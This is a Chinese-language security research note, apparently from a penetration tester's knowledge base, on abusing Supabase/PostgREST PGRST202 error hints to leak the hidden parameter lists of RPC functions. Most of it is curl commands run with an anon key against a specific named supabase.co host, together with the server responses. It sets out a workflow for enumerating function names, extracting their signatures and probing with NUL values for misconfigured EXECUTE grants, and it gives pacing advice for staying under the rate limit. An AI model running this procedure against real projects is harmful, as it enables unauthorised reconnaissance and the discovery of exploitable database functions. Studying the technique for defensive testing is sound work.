# Supabase / PostgREST PGRST202 hint 泄露未知函数完整形参列表

## 0. 一句话结论

`anon` 拿不到 OpenAPI（`GET /rest/v1/` → `401 {"message":"Invalid API key","hint":"Only the \`service_role\` API key can be used for this endpoint."}`）时，
`POST /rest/v1/rpc/<已知函数名>` 传**语义正确但数量不对**的键，PGRST202 的 `hint` 会直接回吐该函数**完整形参列表**。

## 1. 为什么和旧结论不冲突（旧结论的适用边界）

kb#27680 §5 记过「本项目不能逼出未知函数的真实签名」，其做法是：
```json
{"zz_probe_param_name_xyz": null}      → 404 PGRST202，details/hint 只回显假键名
```
**那是错在键名语义**，不是机制不存在。触发条件有两条，缺一不可：

1. 函数名必须**真实存在**（假名走的是"相似函数名推荐"分支，例：`zz_probe_grok_xyz_9x7` → hint 给 `create_grok_order`）；
2. 键名必须**语义接近**真实形参（`p_order_id` / `p_user_id` / `p_cdk_id` 之类），只让**数量**对不上。

## 2. 实测（两条独立命中，均可重放）

```bash
AH=(-H "apikey: $ANON" -H "Authorization: Bearer $ANON" -H 'Content-Type: application/json')
SB=https://gmnlzlvbrzdymemmmjpy.supabase.co

# 命中 1：真函数名 + 2 个语义键（真实签名是 6 参）
curl -sS --noproxy '*' -X POST "$SB/rest/v1/rpc/finish_grok_delivery" "${AH[@]}" \
  -d '{"p_order_id":"\u0000","p_user_id":"\u0000"}'
# → 404 {"code":"PGRST202",
#        "hint":"Perhaps you meant to call the function public.finish_grok_delivery(p_code, p_order_id, p_product, p_state, p_task_id, p_token)"}

# 命中 2：真函数名 + 1 个语义键（真实签名是 3 参）
curl -sS --noproxy '*' -X POST "$SB/rest/v1/rpc/begin_gpt365_pro20_submit" "${AH[@]}" \
  -d '{"p_order_id":"\u0000"}'
# → 404 {"code":"PGRST202",
#        "hint":"Perhaps you meant to call the function public.begin_gpt365_pro20_submit(p_cdk_id, p_order_id, p_owner)"}
```

### 关键：证明 hint 给的是真签名（不是乱猜）

按 hint 的完整形参列表补参，用**全 NUL 毒值**（零写入），响应必须从 `404 PGRST202` 变成 `401 42501`：

```bash
curl -sS --noproxy '*' -X POST "$SB/rest/v1/rpc/finish_grok_delivery" "${AH[@]}" \
  -d '{"p_code":"\u0000","p_order_id":"\u0000","p_product":"\u0000","p_state":"\u0000","p_task_id":"\u0000","p_token":"\u0000"}'
# → 401 {"code":"42501","message":"permission denied for function finish_grok_delivery"}

curl -sS --noproxy '*' -X POST "$SB/rest/v1/rpc/begin_gpt365_pro20_submit" "${AH[@]}" \
  -d '{"p_cdk_id":"\u0000","p_order_id":"\u0000","p_owner":"\u0000"}'
# → 401 {"code":"42501","message":"permission denied for function begin_gpt365_pro20_submit"}
```

`404 → 401` 的跃迁就是签名正确的证明（签名不对会仍然 404）。若跃迁到 `400 22P05`，说明该函数 EXECUTE 漏配（漏洞成立）。

## 3. 操作流程（推荐顺序）

1. 用 PGRST202 存在性 oracle 扫出函数名（`{"zz":null}` 之类，404 里 hint 常给相似名）；
2. 对每个函数名，先投 1～2 个**语义键**（`p_order_id` / `p_user_id` / `p_cdk_id` / `id` / `uid` …）→ 读 hint 拿完整签名；
3. 按完整签名补**全 NUL 毒值** → 三态判读：
   - `401 42501` = 已 REVOKE（阴性，收工）
   - `400 22P05` = EXECUTE 漏配（阳性）
   - `404 PGRST202` = 签名还没对，回第 2 步
4. 全程零写入：`\u0000` 对 PG 全类型不可转换，绑定阶段即失败，函数体永不执行。

## 4. 边界与失败原因

- 函数名不存在时 hint 走「相似名推荐」分支，给的不是签名而是另一个函数名，别误读。
- 键名语义完全无关时（`zz_probe_param_name_xyz`）hint 为 `null` —— 这就是 kb#27680 §5 遇到的情形。
- 若目标未关闭 OpenAPI（`GET /rest/v1/` 带 `Accept: application/openapi+json` 能出文档），直接读 spec 更快，无需此技巧。
- 高频连发会被 Supabase 边缘限流，串行 ≥2s、单函数 ≤3 发。
- 本技巧只解决「签名未知」，不改变「有 EXECUTE ≠ 可利用」的判据：仍需 22P05/200/可观测副作用才能定漏洞。